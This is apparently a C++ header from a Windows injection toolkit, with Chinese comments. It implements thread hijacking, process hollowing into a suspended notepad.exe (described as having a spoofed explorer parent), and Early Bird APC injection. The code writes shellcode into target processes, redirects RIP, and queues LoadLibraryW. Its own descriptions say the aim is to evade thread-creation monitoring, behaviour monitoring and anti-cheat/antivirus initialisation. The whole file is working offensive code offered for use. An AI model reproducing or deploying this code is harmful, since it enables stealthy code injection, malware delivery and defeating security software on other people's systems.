// HijackMethods.h - 线程劫持 / 进程镂空 / Early Bird 注入方法（C++ 版）
#pragma once

#include "IInjectMethod.h"
#include "InjectUtils.h"

namespace receipt {

// ============ 方法 2：线程劫持（Thread Hijacking） ============
struct ThreadHijackMethod : IInjectMethod {
    const wchar_t* name() const override { return L"线程劫持（Thread Hijack）"; }
    const wchar_t* description() const override { return L"挂起目标线程，改写 RIP 指向注入的 shellcode，执行后跳回原地址。不创建新线程，规避线程创建监控。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        HANDLE hProc = ctx.processHandle;
        uint32_t targetTid = InjectUtils::FindThread(ctx.pid);
        if (targetTid == 0)
            return InjectResult::failure(L"未找到可劫持的线程");

        HANDLE hThread = OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME | THREAD_QUERY_INFORMATION, FALSE, targetTid);
        if (!hThread)
            return InjectResult::failure(L"OpenThread 失败：" + std::to_wstring(GetLastError()));

        if (SuspendThread(hThread) == (DWORD)-1) {
            CloseHandle(hThread);
            return InjectResult::failure(L"SuspendThread 失败");
        }

        CONTEXT threadCtx{};
        threadCtx.ContextFlags = CONTEXT_FULL;
        if (!GetThreadContext(hThread, &threadCtx)) {
            ResumeThread(hThread);
            CloseHandle(hThread);
            return InjectResult::failure(L"GetThreadContext 失败");
        }

        uint64_t originalRip = threadCtx.Rip;
        void* loadLib = ResolveLoadLibraryW();

        std::wstring pathWithNull = MakeNullTerminated(ctx.dllPath);
        size_t pathByteLen = pathWithNull.size() * sizeof(wchar_t);
        std::vector<uint8_t> shellcode = BuildHijack(loadLib, originalRip, 0);
        uint32_t total = static_cast<uint32_t>(pathByteLen + shellcode.size() + 0x100);

        void* mem = VirtualAllocEx(hProc, nullptr, total, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!mem) { ResumeThread(hThread); CloseHandle(hThread); return InjectResult::failure(L"VirtualAllocEx 失败"); }

        uint64_t pathAddr = reinterpret_cast<uint64_t>(mem);
        uint64_t shellAddr = pathAddr + pathByteLen + 0x40;
        shellcode = BuildHijack(loadLib, originalRip, pathAddr);

        SIZE_T written = 0;
        if (!WriteProcessMemory(hProc, mem, pathWithNull.c_str(), pathByteLen, &written) ||
            !WriteProcessMemory(hProc, reinterpret_cast<void*>(shellAddr), shellcode.data(), shellcode.size(), &written)) {
            VirtualFreeEx(hProc, mem, 0, MEM_RELEASE);
            ResumeThread(hThread);
            CloseHandle(hThread);
            return InjectResult::failure(L"写入 shellcode 失败");
        }

        threadCtx.Rip = shellAddr;
        if (!SetThreadContext(hThread, &threadCtx)) {
            VirtualFreeEx(hProc, mem, 0, MEM_RELEASE);
            ResumeThread(hThread);
            CloseHandle(hThread);
            return InjectResult::failure(L"SetThreadContext 失败");
        }

        ResumeThread(hThread);
        CloseHandle(hThread);
        Sleep(500);

        wchar_t buf[128];
        swprintf_s(buf, L"线程劫持注入已执行 → PID %u（线程 %u）", ctx.pid, targetTid);
        return InjectResult::success(buf);
    }
};

// ============ 方法 8：Process Hollowing ============
struct ProcessHollowMethod : IInjectMethod {
    const wchar_t* name() const override { return L"进程镂空（Process Hollowing）"; }
    const wchar_t* description() const override { return L"创建挂起宿主进程（notepad.exe，父进程伪装为 explorer），改写主线程 RIP 指向 shellcode 加载 DLL。宿主为合法映像，规避行为监控。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        PROCESS_INFORMATION pi{};
        if (!InjectUtils::CreateSuspendedProcess(L"C:\\Windows\\System32\\notepad.exe", pi))
            return InjectResult::failure(L"创建宿主进程失败：" + std::to_wstring(GetLastError()));

        CONTEXT threadCtx{};
        threadCtx.ContextFlags = CONTEXT_FULL;
        if (!GetThreadContext(pi.hThread, &threadCtx)) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
            return InjectResult::failure(L"获取挂起线程上下文失败");
        }

        uint64_t originalRip = threadCtx.Rip;
        void* loadLib = ResolveLoadLibraryW();

        std::wstring pathWithNull = MakeNullTerminated(ctx.dllPath);
        size_t pathByteLen = pathWithNull.size() * sizeof(wchar_t);
        std::vector<uint8_t> shell = BuildHijack(loadLib, originalRip, 0);
        uint32_t total = static_cast<uint32_t>(pathByteLen + shell.size() + 0x100);

        void* mem = VirtualAllocEx(pi.hProcess, nullptr, total, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!mem) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
            return InjectResult::failure(L"VirtualAllocEx 失败");
        }

        uint64_t pathAddr = reinterpret_cast<uint64_t>(mem);
        uint64_t shellAddr = pathAddr + pathByteLen + 0x40;
        shell = BuildHijack(loadLib, originalRip, pathAddr);

        SIZE_T written = 0;
        WriteProcessMemory(pi.hProcess, mem, pathWithNull.c_str(), pathByteLen, &written);
        WriteProcessMemory(pi.hProcess, reinterpret_cast<void*>(shellAddr), shell.data(), shell.size(), &written);

        threadCtx.Rip = shellAddr;
        SetThreadContext(pi.hThread, &threadCtx);
        ResumeThread(pi.hThread);
        Sleep(800);

        wchar_t buf[256];
        swprintf_s(buf, L"进程镂空注入已执行 → 宿主 notepad (PID %u)", pi.dwProcessId);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        return InjectResult::success(buf);
    }
};

// ============ 方法 9：Early Bird APC ============
struct EarlyBirdMethod : IInjectMethod {
    const wchar_t* name() const override { return L"Early Bird APC（初始化前注入）"; }
    const wchar_t* description() const override { return L"在进程主线程尚未执行入口点前（挂起态）排队 APC，待初始化早期执行 LoadLibraryW，早于反作弊/AV 运行时初始化。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        PROCESS_INFORMATION pi{};
        if (!InjectUtils::CreateSuspendedProcess(L"C:\\Windows\\System32\\notepad.exe", pi))
            return InjectResult::failure(L"创建宿主进程失败：" + std::to_wstring(GetLastError()));

        std::wstring pathWithNull = MakeNullTerminated(ctx.dllPath);
        size_t pathByteLen = pathWithNull.size() * sizeof(wchar_t);
        void* mem = VirtualAllocEx(pi.hProcess, nullptr, pathByteLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!mem) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
            return InjectResult::failure(L"VirtualAllocEx 失败");
        }
        SIZE_T written = 0;
        if (!WriteProcessMemory(pi.hProcess, mem, pathWithNull.c_str(), pathByteLen, &written)) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
            return InjectResult::failure(L"WriteProcessMemory 失败");
        }

        void* loadLib = ResolveLoadLibraryW();
        using NtQueueApcThreadFn = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, PVOID, PVOID);
        auto ntQueueApcThread = reinterpret_cast<NtQueueApcThreadFn>(Resolve(L"ntdll.dll", "NtQueueApcThread"));

        NTSTATUS status = ntQueueApcThread(pi.hThread, loadLib, mem, nullptr, nullptr);
        if (status != 0) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
            wchar_t buf[128];
            swprintf_s(buf, L"NtQueueApcThread 失败（NTSTATUS 0x%X）", (unsigned)status);
            return InjectResult::failure(buf);
        }

        ResumeThread(pi.hThread);
        wchar_t buf[256];
        swprintf_s(buf, L"Early Bird APC 注入已执行 → 宿主 notepad (PID %u)", pi.dwProcessId);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        return InjectResult::success(buf);
    }
};

} // namespace receipt
